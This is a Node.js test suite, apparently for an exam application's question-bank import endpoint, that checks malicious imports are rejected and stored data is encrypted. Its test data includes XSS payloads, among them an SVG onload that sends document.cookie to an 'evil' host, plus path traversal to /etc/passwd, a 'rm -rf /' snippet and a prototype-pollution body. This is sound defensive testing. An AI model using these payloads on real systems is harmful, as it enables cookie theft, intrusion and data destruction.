'use strict';
const test = require('node:test');
const assert = require('node:assert');
const { setup, openExam, readSeed } = require('./helpers');
let env, admin, sa;
test.before(async () => { env = await setup({}, { seed: true }); ({ admin, sa } = await openExam(env)); await env.stepUp(admin, sa); });
test.after(() => env.close());
const base = (o = {}) => Object.assign({ id: 'IMP-' + Math.random().toString(36).slice(2, 8), disciplina: 'Teste', assunto: 'x', nivel: 'dificil', origem: 'autoral', enunciado: 'Quanto é 1+1?', imagem: null, codigo: null, formula: null,
  alternativas: ['A', 'B', 'C', 'D', 'E'].map((i, n) => ({ id: i, texto: 'opção ' + n })), correta: 'B', resolucao: ['soma'], formulas: [], explicacao: 'dois', referencias: [] }, o);
const imp = async (qs, body) => admin.post('/api/admin/bank/import', body || { questoes: qs });

test('TESTE 11: importação legítima (SVG sanitizado, formato do app original)', async () => {
  const q = base({ imagem: { svg: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="3"/></svg>', alt: 'círculo', legenda: 'fig' } });
  const r = await imp([q]); assert.strictEqual(r.status, 200); assert.deepStrictEqual(r.data.imported, [q.id]);
  const lista = (await admin.get('/api/admin/bank')).data.items.find(x => x.id === q.id); assert(lista.imagem.url);
  const im = await admin.get(lista.imagem.url); assert.strictEqual(im.status, 200); assert(im.data.toString().includes('<circle'));
  assert.strictEqual((await imp([q])).data.rejected.length, 1, 'id repetido é rejeitado');
  const listaPura = await admin.req('POST', '/api/admin/bank/import', JSON.parse(JSON.stringify(readSeed().slice(0, 1)))); assert.strictEqual(listaPura.status, 200); assert.strictEqual(listaPura.data.rejected.length, 1, 'formato de lista pura (do app original) é aceito e validado');
});
test('TESTE 11: vetores maliciosos de importação são rejeitados', async () => {
  const evil = [
    base({ imagem: { svg: '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>' } }),
    base({ imagem: { svg: '<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(`//evil/`+document.cookie)"/>' } }),
    base({ imagem: { arquivo: '../../../etc/passwd' } }), base({ imagem: { arquivo: 'http://evil.example/track.png' } }), base({ imagem: { arquivo: 'javascript:alert(1)' } }),
    base({ imagem: { data: 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==' } }),
    base({ imagem: { data: 'data:image/png;base64,' + Buffer.from('<script>alert(1)</script>').toString('base64') } }),
    base({ imagem: { svg: '<svg xmlns="http://www.w3.org/2000/svg"/>', data: 'data:image/png;base64,AAAA' } }),
    base({ id: '../../x' }), base({ id: 'a b' }), base({ nivel: 'facil' }), base({ correta: 'Z' }), base({ enunciado: 'x'.repeat(9000) }), base({ enunciado: 'a\u0000b' }),
    base({ alternativas: [{ id: 'A', texto: 'x' }] }), base({ codigo: { linguagem: 'bash', texto: 'rm -rf /' } }), base({ isAdmin: true }), base({ alternativas: ['A', 'B', 'C', 'D', 'E'].map(i => ({ id: i, texto: 'igual' })) }),
  ];
  const r = await imp(evil); assert.strictEqual(r.status, 200); assert.strictEqual(r.data.imported.length, 0, 'nada malicioso foi importado: ' + JSON.stringify(r.data.imported));
  assert.strictEqual(r.data.rejected.length, evil.length);
  for (const bad of [{ questoes: [] }, { questoes: 'x' }, { questoes: [base()], extra: 1 }, [], 'texto', 42, null]) { const r2 = await imp(null, bad); assert(r2.status === 400 || (r2.status === 200 && r2.data.imported.length === 0), JSON.stringify(bad)); }
  const raw = await admin.req('POST', '/api/admin/bank/import', undefined, { rawBody: '{"questoes":[{"id":"P1","__proto__":{"isAdmin":true}}]}' }); assert.strictEqual(raw.data.imported.length, 0); assert.strictEqual({}.isAdmin, undefined);
  const big = await admin.req('POST', '/api/admin/bank/import', undefined, { rawBody: JSON.stringify({ questoes: [base({ enunciado: 'a'.repeat(9 * 1024 * 1024) })] }) }); assert.strictEqual(big.status, 413);
  assert.strictEqual((await admin.get('/api/admin/bank')).data.items.filter(q => q.id.startsWith('IMP-')).length, 1, 'banco só contém a importação legítima');
});
test('PNG válido é aceito e servido com tipo/CSP corretos; nunca como HTML', async () => {
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.from([0, 0, 0, 0]), Buffer.from('IEND'), Buffer.from([0xae, 0x42, 0x60, 0x82])]);
  const q = base({ imagem: { data: 'data:image/png;base64,' + png.toString('base64'), alt: 'p' } }); assert.strictEqual((await imp([q])).data.imported.length, 1);
  const url = (await admin.get('/api/admin/bank')).data.items.find(x => x.id === q.id).imagem.url; const r = await admin.get(url);
  assert.strictEqual(r.headers.get('content-type'), 'image/png'); assert.strictEqual(r.headers.get('x-content-type-options'), 'nosniff'); assert(r.headers.get('content-security-policy').includes('sandbox'));
});
test('questões importadas entram cifradas e o gabarito fica em base separada', async () => {
  const q = base({ id: 'SEP-1', enunciado: 'ENUNCIADO-SECRETO-XYZ', explicacao: 'EXPLICACAO-SECRETA-XYZ' }); await imp([q]);
  const dump = t => env.ctx.db[t].prepare(t === 'bank' ? 'SELECT * FROM questions' : 'SELECT * FROM answer_keys').all().map(r => JSON.stringify(r)).join('');
  assert(!dump('bank').includes('ENUNCIADO-SECRETO') && !dump('grading').includes('EXPLICACAO-SECRETA'), 'cifrado em repouso');
  assert(!dump('bank').includes('EXPLICACAO') && !dump('bank').includes('correta'), 'bank.db não contém dados de correção');
  assert.strictEqual(env.ctx.db.bank.prepare("SELECT name FROM sqlite_master WHERE name LIKE '%key%'").all().length, 0);
});
test('desativar questão a retira de novas provas; exportação do banco é restrita e auditada', async () => {
  assert.strictEqual((await admin.post('/api/admin/bank/SEP-1/active', { active: false })).status, 200); assert.strictEqual(env.ctx.bank.stats().total - env.ctx.bank.stats().ativas, 1);
  const ex = await admin.get('/api/admin/bank/export'); assert.strictEqual(ex.status, 200); const j = Buffer.isBuffer(ex.data) ? JSON.parse(ex.data.toString()) : ex.data; assert(j.questoes.length >= 36 && j.questoes.every(q => q.correta));
  const again = await env.ctx.bank.importBatch(j, { id: 'x', role: 'superadmin' }, 'import'); assert.strictEqual(again.imported.length, 0, 'banco exportado é reimportável (ids existentes são rejeitados)');
  assert((await env.ctx.audit.list({ action: 'bank.export' })).length === 1);
});
